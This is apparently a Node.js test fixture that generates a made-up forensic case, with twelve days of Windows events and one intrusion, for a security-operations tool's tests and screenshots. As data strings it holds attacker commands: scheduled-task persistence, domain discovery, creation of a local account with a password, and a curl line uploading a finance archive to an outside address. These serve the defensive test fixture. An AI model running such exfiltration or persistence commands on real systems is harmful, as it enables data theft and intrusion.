// A made-up case for tests, screenshots and the help pictures: twelve quiet days in a small company and one intrusion, told
// with harmless programs and commands only. Nothing in it is an attack string, so no antivirus has a reason to touch it.
// Detections come in as Hayabusa JSONL (soc-server import); processes, connections and log files are written into the case
// database, as an analysis of .evtx files would.
//   node tests/e2e/lib/demo-case.cjs <case dir>
const { execFileSync } = require('child_process');
const fs = require('fs');
const path = require('path');
const ROOT = path.resolve(__dirname, '..', '..', '..');

const T0 = Date.UTC(2026, 10, 2); // Monday, 2 November 2026
const at = (day, h, m = 0, s = 0) => T0 + ((day * 24 + h) * 60 + m) * 60000 + s * 1000;
const iso = (ms, us = 0) => new Date(ms).toISOString().replace(/\.(\d{3})Z$/, (_, x) => `.${x}${String(us).padStart(3, '0')}Z`);
const DOM = 'NORDWIND';
const HOSTS = { 'WS-017': '10.20.1.17', 'WS-022': '10.20.1.22', FS01: '10.20.2.5', DC01: '10.20.2.1', WEB02: '10.20.3.9' };
const USERS = { 'WS-017': 'a.khalil', 'WS-022': 'm.haddad', FS01: 'svc_backup', DC01: 'svc_sync', WEB02: 'web_pool' };
const SYS = 'Microsoft-Windows-Sysmon/Operational';
let seed = 7;
const rnd = (n) => { seed = (seed * 48271) % 2147483647; return seed % n; };
const uuid = (n) => `a1b2c3d4-0000-4000-8000-${String(n).padStart(12, '0')}`;
const pguid = (n) => `7f0c11aa-${String(n).padStart(4, '0')}-6900-0000-001000000000`;

function story() {
  const procs = [], dets = [], conns = [];
  let pn = 0, rec = 1000;
  const proc = (host, ms, image, cmd, parent, user, pid) => {
    const p = { n: ++pn, host, ms, image, cmd, parent, user: user ?? `${DOM}\\${USERS[host]}`, pid: pid ?? 2000 + pn * 4, guid: pguid(pn) };
    procs.push(p);
    return p;
  };
  const det = (ms, host, level, title, rule, channel, eid, details, extra = {}, tactics = [], tags = []) =>
    dets.push({ ms, row: { Timestamp: iso(ms, rnd(1000)), RuleTitle: title, Level: level, Computer: `${host}.nordwind.example`, Channel: channel, EventID: eid, RecordID: ++rec, MitreTactics: tactics, MitreTags: tags, OtherTags: [], Details: details, AllFieldInfo: { ...details, ...extra }, RuleFile: `demo_${rule}.yml`, RuleID: uuid(rule), RuleAuthor: 'Demo', RuleCreationDate: '2026-01-10', RuleModifiedDate: '2026-06-01', Status: 'stable', EvtxFile: `C:\\Evidence\\${host}\\${channel.replace(/^Microsoft-Windows-/, '').replace(/\//g, '%4')}.evtx` } });
  const started = (p, level, title, rule, tactics, tags) => det(p.ms, p.host, level, title, rule, SYS, 1, { CommandLine: p.cmd, Image: p.image, ParentImage: p.parent?.image ?? 'C:\\Windows\\explorer.exe', User: p.user }, { ProcessGuid: p.guid, ProcessId: p.pid, ParentCommandLine: p.parent?.cmd ?? '', ParentProcessGuid: p.parent?.guid ?? '', CurrentDirectory: 'C:\\Users\\', IntegrityLevel: 'Medium' }, tactics, tags);
  const conn = (ms, src, dst, proto, outcome, eid, user, port) => conns.push({ ms, src, sk: HOSTS[src] ? 'host' : 'ip', dst, dk: HOSTS[dst] ? 'host' : 'ip', proto, outcome, eid, user, port });

  // ---- twelve ordinary days
  for (let d = 0; d < 12; d++) {
    const work = d % 7 < 5;
    for (const h of Object.keys(HOSTS)) {
      const boot = proc(h, at(d, 6, rnd(20)), 'C:\\Windows\\System32\\services.exe', 'C:\\Windows\\system32\\services.exe', null, 'NT AUTHORITY\\SYSTEM');
      const shell = proc(h, at(d, 7, 30 + rnd(25)), 'C:\\Windows\\explorer.exe', 'C:\\Windows\\Explorer.EXE', null);
      for (const [img, cmd] of [['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'chrome.exe --restore-last-session'], ['C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', '"EXCEL.EXE" "Q3 planning.xlsx"'], ['C:\\Program Files\\Teams\\ms-teams.exe', 'ms-teams.exe --autostart']]) if (work || h === 'WEB02') proc(h, at(d, 8, rnd(59)), img, cmd, shell);
      const svc = proc(h, at(d, 6, 30), 'C:\\Windows\\System32\\svchost.exe', 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p', boot, 'NT AUTHORITY\\SYSTEM');
      det(svc.ms, h, 'informational', 'Service Process Started', 1, SYS, 1, { CommandLine: svc.cmd, Image: svc.image, ParentImage: boot.image, User: svc.user }, { ProcessGuid: svc.guid, ProcessId: svc.pid }, ['Exec'], ['T1543']);
      for (let i = 0; i < (work ? 4 : 2); i++) det(at(d, 7 + rnd(11), rnd(60), rnd(60)), h, 'informational', 'Successful Logon', 2, 'Security', 4624, { TargetUserName: USERS[h], TargetDomainName: DOM, LogonType: i ? 3 : 2, IpAddress: i ? HOSTS.DC01 : '-', WorkstationName: h }, { LogonProcessName: 'Kerberos', TargetLogonId: `0x${(rnd(900000) + 100000).toString(16)}` });
      if (rnd(3) === 0) det(at(d, 9 + rnd(8), rnd(60)), h, 'low', 'Software Update Installed', 3, 'System', 7045, { ServiceName: 'Contoso Updater', ImagePath: 'C:\\Program Files\\Updater\\updater.exe', StartType: 'auto start' }, {}, ['Persis'], ['T1543.003']);
    }
    for (let i = 0; i < (work ? 9 : 3); i++) {
      conn(at(d, 8 + rnd(9), rnd(60)), ['WS-017', 'WS-022'][rnd(2)], 'FS01', 'SMB', 'ok', 5140, 'a.khalil', '445');
      conn(at(d, 8 + rnd(9), rnd(60)), ['WS-017', 'WS-022', 'FS01', 'WEB02'][rnd(4)], 'DC01', 'Kerberos', 'ok', 4768, 'a.khalil', '88');
      conn(at(d, rnd(24), rnd(60)), `203.0.113.${10 + rnd(30)}`, 'WEB02', 'HTTPS', 'ok', 3, null, '443');
      conn(at(d, 8 + rnd(9), rnd(60)), 'WS-022', `198.51.100.${20 + rnd(12)}`, 'HTTPS', 'ok', 3, null, '443');
    }
  }
  // ---- the intrusion: Thursday, 12 November
  const D = 10;
  const shell = proc('WS-017', at(D, 7, 58), 'C:\\Windows\\explorer.exe', 'C:\\Windows\\Explorer.EXE', null);
  const mail = proc('WS-017', at(D, 8, 12), 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', '"OUTLOOK.EXE"', shell);
  const word = proc('WS-017', at(D, 8, 41, 7), 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', '"WINWORD.EXE" /n "C:\\Users\\a.khalil\\Downloads\\Invoice_4471.docm"', mail);
  started(word, 'high', 'Mail Attachment Opened in Word', 10, ['InitAccess'], ['T1566.001']);
  const script = proc('WS-017', at(D, 8, 41, 52), 'C:\\Windows\\System32\\wscript.exe', 'wscript.exe C:\\Users\\a.khalil\\AppData\\Roaming\\invoice-viewer.js', word);
  started(script, 'critical', 'Office Program Starts a Script', 11, ['Exec'], ['T1059.007']);
  const task = proc('WS-017', at(D, 8, 44, 10), 'C:\\Windows\\System32\\schtasks.exe', 'schtasks.exe /create /tn "Invoice Helper" /tr C:\\ProgramData\\helper.exe /sc onlogon', script);
  started(task, 'high', 'Scheduled Task Runs a Program From ProgramData', 12, ['Persis'], ['T1053.005']);
  const helper = proc('WS-017', at(D, 8, 46, 31), 'C:\\ProgramData\\helper.exe', 'C:\\ProgramData\\helper.exe --quiet', script);
  started(helper, 'high', 'Program Runs From a User-Writable Folder', 13, ['Exec'], ['T1204.002']);
  for (const [m, cmd] of [[2, 'net.exe user /domain'], [3, 'net.exe view \\\\FS01'], [5, 'ipconfig.exe /all'], [6, 'nltest.exe /dclist:nordwind']]) started(proc('WS-017', at(D, 9, m, 14), `C:\\Windows\\System32\\${cmd.split(' ')[0]}`, cmd, helper), 'medium', 'Accounts and Shares Listed', 14, ['Disc'], ['T1087.002']);
  started(proc('WS-017', at(D, 9, 15, 40), 'C:\\Windows\\System32\\net.exe', 'net.exe user support Welcome-2026 /add', helper), 'high', 'New Local Account Created', 15, ['Persis', 'PrivEsc'], ['T1136.001']);
  for (let i = 0; i < 26; i++) {
    const ms = at(D, 9, 31, i * 7);
    det(ms, 'FS01', 'medium', 'Failed Logon', 16, 'Security', 4625, { TargetUserName: i % 3 ? 'administrator' : 'support', TargetDomainName: DOM, LogonType: 3, IpAddress: HOSTS['WS-017'], WorkstationName: 'WS-017', SubStatus: '0xc000006a' }, { Status: '0xc000006d' }, ['CredAccess'], ['T1110']);
    conn(ms, 'WS-017', 'FS01', 'Network logon', 'fail', 4625, 'administrator', '445');
  }
  det(at(D, 10, 7, 22), 'FS01', 'high', 'Remote Desktop Logon by a New Account', 17, 'Security', 4624, { TargetUserName: 'support', TargetDomainName: DOM, LogonType: 10, IpAddress: HOSTS['WS-017'], WorkstationName: 'WS-017' }, { LogonProcessName: 'User32' }, ['LatMov'], ['T1021.001']);
  conn(at(D, 10, 7, 22), 'WS-017', 'FS01', 'RDP', 'ok', 4624, 'support', '3389');
  const rsh = proc('FS01', at(D, 10, 8), 'C:\\Windows\\explorer.exe', 'C:\\Windows\\Explorer.EXE', null, `${DOM}\\support`);
  const zip = proc('FS01', at(D, 10, 21, 3), 'C:\\Program Files\\7-Zip\\7z.exe', '7z.exe a D:\\Temp\\q3.7z D:\\Finance\\2026\\Q3', rsh, `${DOM}\\support`);
  started(zip, 'medium', 'Folder of a File Server Packed Into an Archive', 18, ['Collect'], ['T1560.001']);
  const up = proc('FS01', at(D, 10, 48, 9), 'C:\\Windows\\System32\\curl.exe', 'curl.exe -T D:\\Temp\\q3.7z https://203.0.113.44/drop/', rsh, `${DOM}\\support`);
  started(up, 'critical', 'File Sent to an Address on the Internet', 19, ['Exfil'], ['T1048']);
  for (let i = 0; i < 42; i++) conn(at(D, 10, 48, 10 + i * 20), 'FS01', '203.0.113.44', 'HTTPS', 'ok', 3, 'support', '443');
  det(at(D, 11, 5, 44), 'FS01', 'critical', 'Security Log Cleared', 20, 'Security', 1102, { SubjectUserName: 'support', SubjectDomainName: DOM }, { Channel: 'Security' }, ['Stealth'], ['T1070.001']);
  det(at(D, 11, 20, 3), 'DC01', 'high', 'Account Added to a Privileged Group', 21, 'Security', 4728, { MemberName: 'CN=support,OU=Staff,DC=nordwind,DC=example', TargetUserName: 'Domain Admins', SubjectUserName: 'support', SubjectDomainName: DOM }, {}, ['PrivEsc'], ['T1098']);
  dets.sort((a, b) => a.ms - b.ms);
  return { procs, dets, conns };
}

/** Write the case folder. Returns numbers the tests compare with. `own`: rules (their last two digits) that count as your own
 *  Sigma rules, for the custom Sigma timeline. */
function makeDemoCase(dir, { server, env = process.env, name = 'Nordwind demo', own = [] } = {}) {
  const exe = server ?? [path.join(ROOT, 'dist', 'soc-server.exe'), path.join(ROOT, 'target', 'debug', 'soc-server.exe')].find((p) => fs.existsSync(p));
  const { procs, dets, conns } = story();
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(path.dirname(dir), { recursive: true });
  const jsonl = `${dir}.jsonl`;
  fs.writeFileSync(jsonl, dets.map((d) => JSON.stringify(d.row)).join('\n') + '\n');
  execFileSync(exe, ['import', '--case', dir, '--name', name, '--file', jsonl], { env, stdio: 'ignore', timeout: 120000 });
  const { DatabaseSync } = require('node:sqlite');
  const db = new DatabaseSync(path.join(dir, 'case.sqlite'));
  db.exec('BEGIN');
  for (const n of own) db.prepare("UPDATE alerts SET source = 'custom', source_name = 'nordwind-rules' WHERE rule_id = ?").run(`a1b2c3d4-0000-4000-8000-${String(n).padStart(12, '0')}`);
  if (own.length) fs.rmSync(path.join(dir, 'discover', 'CURRENT'), { force: true }); // the search index is made again when the case is opened
  const us = (ms) => ms * 1000;
  // "state" is there since 2.2: the case can be made with the program of an older version, too (work/check30/upgrade.cjs)
  const [col, val] = db.prepare('PRAGMA table_info(files)').all().some((x) => x.name === 'state') ? [', state', ",'done'"] : ['', ''];
  const f = db.prepare(`INSERT INTO files(path, norm_path, sha256, size, host, host_source, channel, records, first_ts, last_ts, input_root${col}) VALUES (?,?,?,?,?,'Computer field',?,?,?,?,'C:\\Evidence'${val})`);
  for (const h of Object.keys(HOSTS)) for (const [ch, n] of [['Security', 41000], [SYS, 18500], ['System', 2100]]) {
    const p = `C:\\Evidence\\${h}\\${ch.replace(/^Microsoft-Windows-/, '').replace(/\//g, '%4')}.evtx`;
    f.run(p, p.toLowerCase(), 'd'.repeat(64), n * 900, h, ch, n + rnd(900), us(at(0, 6)), us(at(11, 18)));
  }
  const p = db.prepare("INSERT INTO processes(pkey, uid, host, guid, pid, parent_key, parent_guid, image, cmdline, parent_image, user, logon_id, integrity, ts, source) VALUES (?,?,?,?,?,?,?,?,?,?,?,'0x3e7','Medium',?,'Sysmon 1')");
  for (const x of procs) p.run(`g:${x.guid}`, 5e12 + x.n, x.host, x.guid, x.pid, x.parent ? `g:${x.parent.guid}` : null, x.parent?.guid ?? null, x.image, x.cmd, x.parent?.image ?? null, x.user, us(x.ms));
  const c = db.prepare('INSERT INTO conns(ts, src, src_kind, src_ip, dst, dst_kind, observed_on, proto, port, outcome, user, event_id, uid, level) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,0)');
  conns.forEach((x, i) => c.run(us(x.ms), x.src, x.sk, HOSTS[x.src] ?? x.src, x.dst, x.dk, x.dk === 'host' ? x.dst : x.src, x.proto, x.port, x.outcome, x.user, x.eid, 6e12 + i));
  const ip = db.prepare("INSERT OR IGNORE INTO host_ips(host, ip, source) VALUES (?,?,'demo')");
  for (const [h, a] of Object.entries(HOSTS)) ip.run(h, a);
  db.exec('COMMIT');
  db.close();
  fs.rmSync(jsonl, { force: true });
  const by = (l) => dets.filter((d) => d.row.Level === l).length;
  return { detections: dets.length, critical: by('critical'), high: by('high'), medium: by('medium'), low: by('low'), informational: by('informational'), processes: procs.length, connections: conns.length };
}
module.exports = { makeDemoCase, HOSTS, at };
if (require.main === module) console.log(JSON.stringify(makeDemoCase(path.resolve(process.argv[2]), { env: { ...process.env } })));
